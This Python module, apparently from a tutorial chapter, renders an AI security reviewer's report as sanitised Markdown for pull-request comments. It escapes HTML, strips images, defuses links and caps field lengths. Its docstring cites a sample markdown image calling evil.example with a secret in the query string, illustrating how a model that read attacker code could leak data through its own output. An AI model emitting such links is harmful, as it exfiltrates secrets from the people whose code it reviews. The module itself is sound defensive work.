"""Chapter 7, Topic 64: render a report as Markdown that is safe to post as a PR comment.

Every field comes from a model that read attacker-controlled code, so the
renderer treats it all as hostile:
- HTML is escaped, so no tag reaches the page;
- Markdown images are removed entirely: a PR page fetches image URLs as soon
  as anyone opens it, so ![x](https://evil.example/?d=<secret>) would leak
  data with no click at all;
- links (inline, reference, autolinks and bare URLs) become inline code: a
  reader can still see where they point, but nothing is clickable;
- each field is capped, so one runaway field cannot bury the rest.
The report is already redacted (review.py). The renderer never sees a
placeholder's original value, so it cannot put one back.

Chapter 9 posts this to pull requests (reviewer/ci/), with each finding's id
so a reviewer can accept one risk with an "accept-risk:<id>" label.
"""

from __future__ import annotations

import html
import re

CAPS = {"title": 200, "evidence": 300, "recommendation": 600, "reason": 300}
DEFAULT_CAP = 200
IMAGE = re.compile(r"!\[[^\]]*\]\([^)]*\)|!\[[^\]]*\]\[[^\]]*\]|<img\b[^>]*>", re.I)
LINK = re.compile(r"\[([^\]]*)\]\(([^)\s]*)[^)]*\)")
REF_LINK = re.compile(r"\[([^\]]*)\]\[[^\]]*\]")
REF_DEF = re.compile(r"^\s*\[[^\]]+\]:\s*\S+.*$", re.M)
AUTOLINK = re.compile(r"<((?:https?|ftp|mailto):[^>\s]+)>", re.I)
BARE_URL = re.compile(r"\b(?:https?|ftp)://[^\s`<>]+|\bwww\.[^\s`<>]+", re.I)
SEVERITY_ORDER = ["critical", "high", "medium", "low", "info"]


def code(text: str) -> str:
    """Inline code that cannot be closed early by a backtick in the text."""
    return "`" + text.replace("`", "'") + "`"


def clean(text: object, cap: int = DEFAULT_CAP) -> str:
    """One model-written field, made inert and capped."""
    text = " ".join(str(text or "").split())  # one line: no headings, lists or tables injected
    text = text.replace("`", "'")  # a stray backtick could close one of our code spans early
    if len(text) > cap:
        text = text[:cap - 1] + "…"
    text = IMAGE.sub("", text)
    text = REF_DEF.sub("", text)
    spans: list[str] = []  # inline code is built first, then protected from escaping

    def keep(snippet: str) -> str:
        spans.append(code(snippet))
        return f"\x00{len(spans) - 1}\x00"

    text = LINK.sub(lambda m: keep(f"{m[1]} ({m[2]})" if m[1] else m[2]), text)
    text = REF_LINK.sub(lambda m: keep(m[1]), text)
    text = AUTOLINK.sub(lambda m: keep(m[1]), text)
    text = BARE_URL.sub(lambda m: keep(m[0]), text)
    text = html.escape(text, quote=False)
    text = re.sub(r"([\\*_\[\]!|])", r"\\\1", text)  # emphasis, brackets and table pipes stay literal
    return re.sub("\x00(\\d+)\x00", lambda m: spans[int(m[1])], text)


def finding_md(f: dict) -> str:
    where = code(f"{f.get('file', '?')}:{f.get('line', '?')}")
    head = f"**{clean(f.get('severity', '?'), 10).upper()}** {where} {clean(f.get('title'), CAPS['title'])}"
    meta = [f"id: {code(clean(f.get('id'), 12))}" if f.get("id") else "",  # Chapter 9: for accept-risk
            clean(f.get("cwe"), 20) if f.get("cwe") else "", f"status: {clean(f.get('status'), 20)}"
            if f.get("status") else "", f"sources: {clean(', '.join(f.get('sources', [])), 80)}"
            if f.get("sources") else ""]
    lines = [f"- {head}", f"  - {' · '.join(m for m in meta if m)}"]
    if f.get("evidence"):
        lines.append(f"  - evidence: {clean(f['evidence'], CAPS['evidence'])}")
    if f.get("recommendation"):
        lines.append(f"  - fix: {clean(f['recommendation'], CAPS['recommendation'])}")
    if f.get("status") == "needs_human":
        lines.append(f"  - why a human: {clean(f.get('verification', {}).get('reason'), CAPS['reason'])}")
    return "\n".join(lines)


def render(report: dict, max_findings: int = 50) -> str:
    findings = report.get("findings", report.get("partial_findings", []))
    findings = sorted(findings, key=lambda f: SEVERITY_ORDER.index(f.get("severity", "info"))
                      if f.get("severity") in SEVERITY_ORDER else len(SEVERITY_ORDER))
    status, top = clean(report.get("status"), 20), clean(report.get("max_severity"), 20)
    out = [f"### Automated security review: {status}",
           f"Commit {code(str(report.get('commit', '?'))[:12])} · highest severity: **{top}** · "
           f"{len(findings)} finding(s)", ""]
    if report.get("status") == "incomplete":
        stopped = ", ".join(f"{clean(s.get('specialist'), 30)} ({clean(s.get('stop_reason'), 40)})"
                            for s in report.get("incomplete_specialists", []))
        out += [f"> Incomplete review: {stopped}. These findings are partial.", ""]
    out += [finding_md(f) for f in findings[:max_findings]] or ["No findings."]
    if len(findings) > max_findings:
        out.append(f"\n…and {len(findings) - max_findings} more in the full report.")
    return "\n".join(out) + "\n"
